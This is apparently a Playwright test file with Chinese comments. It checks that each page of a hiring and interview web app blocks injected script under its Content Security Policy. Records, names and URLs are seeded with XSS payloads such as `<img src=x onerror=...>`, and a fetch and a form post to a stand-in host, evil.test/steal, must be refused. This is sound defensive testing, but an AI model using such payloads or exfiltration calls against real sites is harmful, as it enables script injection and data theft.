// 每一頁都擋得住塞進來的程式，而且自己的程式照常（真瀏覽器）。約定在 CONTRACT.md「網頁的安全規則」。寫功能的人不能改這個檔。
// 頁面從 app/ 自動找：新的頁面不用加進來；網址有 [參數] 的，在 VALUES 加一行，沒加就失敗。
// 其他頁面檢查打開的每一頁，標頭與違規訊息由 tests/pages-strict.ts 看。
import assert from "node:assert/strict";
import { readdirSync } from "node:fs";
import { join } from "node:path";
import { chromium, type Page } from "playwright";
import type { Db } from "../../core/db.ts";
import type { Staff } from "../../core/scores.ts";
import { openCompany } from "../../core/tenants.ts";
import type { Pages } from "../../scripts/pages-kit.ts";
import { ALIVE, ATTACKS, attack, LISTEN, type Page as Seen } from "../csp-kit.ts";
import { closingKit } from "../closing-kit.ts";
import { strict } from "../pages-strict.ts";
import { openJob } from "./candidates.ts";

const evil = (what: string) => `</script><script>hit("${what}")</script><img src=x onerror=hit("${what}")>`;
/** 姓名這類欄位比較短 */
const short = (what: string) => `<img src=x onerror=hit("${what}")>`;
const seen = (p: Page) => p.evaluate(() => { const w = window as unknown as Seen; return { hits: w.hits, refused: w.refused }; });
const text = (p: Page) => p.evaluate(() => [document.body.innerText, ...[...document.querySelectorAll("textarea, input")].map((e) => (e as HTMLInputElement).value)].join("\n"));

/** 開一家公司，每一種會顯示出來的資料都塞程式。pages 是從 app/ 找到的每一頁（built：正式版，沒有 .dev 的）。tests/csp-verify.ts 也用。 */
export async function filled(t: Pick<Pages, "db">, email: string, built = false) {
  const site: Db = { tx: (run) => run(t.db), end: async () => {} }, k = closingKit(() => site);
  const { tenant, ids } = await openCompany(site, `安全公司${short("company")}`, [{ email, name: `員${short("member")}`, admin: true, hire: true }, { email: "iv@csp.test", name: "面試官" }, { email: "other@csp.test", name: "別的負責人", hire: true }]);
  const [lead, iv, other] = ids.map((me): Staff => ({ me, tenant })) as [Staff, Staff, Staff], job = await openJob(t as Pages, tenant, lead.me, `職缺${short("job")}`);
  const c = await k.company({ tenant, admin: lead, lead, other, onJob: iv, iv: lead, job, job2: job });
  const r = await k.interview(c, { name: `姓名${short("name")}`, team: [lead, iv], talk: [["interviewer", "請說"], ["candidate", evil("line")], ["interviewer", "再說"], ["candidate", evil("line2")], ["interviewer", "還有"], ["candidate", "沒有了"]] });
  const live = await k.interview(c, { name: `收音${short("live")}`, status: "live", talk: [["candidate", evil("line")]] });
  await k.f.add("resumes", { tenant_id: tenant, candidate_id: r.candidate, body: evil("resume") });
  await k.f.add("requests", { tenant_id: tenant, candidate_id: r.candidate, kind: "correct", body: evil("request") });
  await k.put(r, lead, [3, 3, 3, 3], true, evil("reason"));
  await k.putAi(r, undefined, evil("ai"));
  const { token } = await k.f.link(tenant, r.candidate, c.notice);
  const VALUES: Record<string, string> = {
    "/c/[token]": `/c/${token}`, "/candidates/[id]": `/candidates/${r.candidate}`, "/closing/[id]": `/closing/${r.candidate}`, "/compare/[job]": `/compare/${job}`,
    "/compare/[job]/[candidate]": `/compare/${job}/${r.candidate}`, "/interviews/[id]": `/interviews/${live.id}`, "/interviews/device": `/interviews/device?challenge=${"A".repeat(43)}&state=s`,
    "/dev/ask": `/dev/ask?job=${job}`, "/jobs/[id]": `/jobs/${job}`, "/scores/[id]": `/scores/${r.id}`
  };
  const app = join(import.meta.dirname, "../../app");
  const found = readdirSync(app, { recursive: true, encoding: "utf8" }).filter((f) => /(?:^|\/)page\.(?:dev\.)?tsx$/.test(f) && !(built && f.endsWith(".dev.tsx"))).map((f) => `/${f.split("/").slice(0, -1).join("/")}`).sort();
  assert.ok(found.length >= (built ? 20 : 24), "找不到頁面");
  assert.deepEqual(found.filter((f) => f.includes("[") && !VALUES[f]), [], "新的頁面網址有參數：在 VALUES 加一行，才會檢查到");
  return { lead, pages: found.map((f) => VALUES[f] ?? f) };
}
/** 塞了什麼。要真的顯示在某一頁，才算檢查過。 */
export const TOLD = ["company", "member", "job", "name", "line", "resume", "request", "reason", "ai", "live"];
export const told = async (p: Page) => [...(await text(p)).matchAll(/hit\("(\w+)"\)/g)].map((m) => m[1]!);

async function csp(t: Pages) {
  const email = "csp@csp.test", { pages: real } = await filled(t, email);
  const pages = [...real, `/login?error=${encodeURIComponent(evil("error"))}`, `/${encodeURIComponent(evil("path"))}?q=${encodeURIComponent(evil("query"))}`, "/%E0%A4%A"];

  // ---- 平常打開：自己的程式照常，資料裡的程式只是字，沒有任何違規 ----
  const page = await t.as(email), shown = new Set<string>(), nonces = new Set<string>();
  await page.addInitScript(LISTEN);
  for (const path of pages) {
    const got = (await page.goto(t.base + path))!;
    if (real.includes(path)) assert.deepEqual([got.status(), new URL(page.url()).pathname], [200, new URL(t.base + path).pathname], `${path} 沒有真的打開`);
    await page.waitForFunction(ALIVE, undefined, { timeout: 15_000 }).catch(() => assert.fail(`${path}：頁面自己的程式沒有跑起來`));
    assert.deepEqual(await seen(page), { hits: [], refused: [] }, path);
    for (const what of await told(page)) shown.add(what);
    nonces.add(got.headers()["content-security-policy"]!);
  }
  assert.equal(nonces.size, pages.length, "每次打開的 nonce 都要不同");
  // 要真的顯示出來，上面才算檢查過
  for (const what of TOLD) assert.ok(shown.has(what), `「${what}」沒有出現在任何一頁`);

  // ---- 在網頁裡換頁，也不會有違規 ----
  await page.goto(t.base);
  // 等到標題換了才算換完：只等網路安靜時，首頁可能還在載入，會撞上下面故意弄壞的資料庫功能
  for (const name of ["應徵者", "面試", "評分", "職缺"]) { await page.getByRole("navigation", { name: "主選單" }).getByRole("link", { name, exact: true }).click(); await page.getByRole("heading", { level: 1, name, exact: true }).waitFor(); await page.waitForLoadState("networkidle"); }
  assert.deepEqual(await seen(page), { hits: [], refused: [] }, "換頁");

  // 伺服器出錯的頁面也一樣
  const state = await page.context().storageState();
  const own = await chromium.launch({ channel: "chrome" });
  try {
    await t.db("alter function iv.closing_counts() rename to closing_counts_away");
    try {
      const ctx = await own.newContext({ storageState: state }), broken = await ctx.newPage();
      await ctx.addInitScript(LISTEN);
      assert.equal((await broken.goto(`${t.base}/closing`))!.status(), 500);
      await broken.getByRole("heading", { name: "暫時無法使用" }).waitFor();
      await broken.waitForFunction(ALIVE);
      assert.deepEqual(await seen(broken), { hits: [], refused: [] }, "錯誤頁");
      assert.deepEqual((await attack(own, `${t.base}/closing`, { state })).hits, [], "錯誤頁");
      await ctx.close();
    } finally { await t.db("alter function iv.closing_counts_away() rename to closing_counts"); }

    // ---- 直接塞進網頁：拿掉規則時全部都會跑（證明攻擊是真的），有規則時一個都不跑，每一頁都試 ----
    const bare = await attack(own, `${t.base}/login`, { strip: true });
    assert.deepEqual([...bare.hits].sort(), [...ATTACKS].sort(), "沒有規則時應該全部跑得起來，不然檢查不算數");
    assert.deepEqual((await attack(own, `${t.base}/login`, { right: true })).hits, ["正確的nonce"], "只有帶著正確 nonce 的可以跑");
    for (const path of pages) {
      const got = await attack(own, t.base + path, { state });
      assert.deepEqual(got.hits, [], `${path} 擋不住`);
      assert.ok(got.refused.length >= 8, `${path} 沒有看到瀏覽器擋下來：${got.refused}`);
    }

    // ---- 其他限制：連線、送出表單、被別的網站放進框裡 ----
    const ctx = await own.newContext({ storageState: state }), p = await ctx.newPage();
    await ctx.addInitScript(LISTEN);
    await ctx.route(/evil\.test/, (r) => r.fulfill({ contentType: "text/html", headers: { "access-control-allow-origin": "*" }, body: `<iframe src="${t.base}/login"></iframe>` }));
    await p.goto(`${t.base}/login`);
    const tries = await p.evaluate(async () => {
      const w = window as unknown as Seen, out: Record<string, string[]> = {};
      for (const url of ["ipc://localhost/live_state", "http://ipc.localhost/live_state", "/login", "https://evil.test/steal"]) {
        w.refused.length = 0;
        await fetch(url).catch(() => {});
        await new Promise((ok) => setTimeout(ok, 100));
        out[url] = [...w.refused];
      }
      w.refused.length = 0;
      const f = document.createElement("form"); f.method = "post"; f.action = "https://evil.test/steal"; document.body.append(f); f.submit();
      await new Promise((ok) => setTimeout(ok, 300));
      out.form = [...w.refused];
      return out;
    });
    assert.deepEqual([tries["ipc://localhost/live_state"], tries["http://ipc.localhost/live_state"], tries["/login"]], [[], [], []], "桌面 App 叫外殼、連自己的網站不能被擋");
    assert.match(tries["https://evil.test/steal"]!.join(), /connect-src/);
    assert.match(tries.form!.join(), /form-action/);
    await p.goto("https://evil.test/");
    await p.waitForTimeout(500);
    // 擋下來時瀏覽器會換成自己的「遭到封鎖」頁
    assert.equal(p.frames().length, 2);
    assert.notEqual(await p.frames()[1]!.evaluate(() => document.querySelector("h1")?.textContent ?? "").catch(() => ""), "面試官", "被別的網站放進框裡");
  } finally { await own.close(); }
}
export default strict(csp);
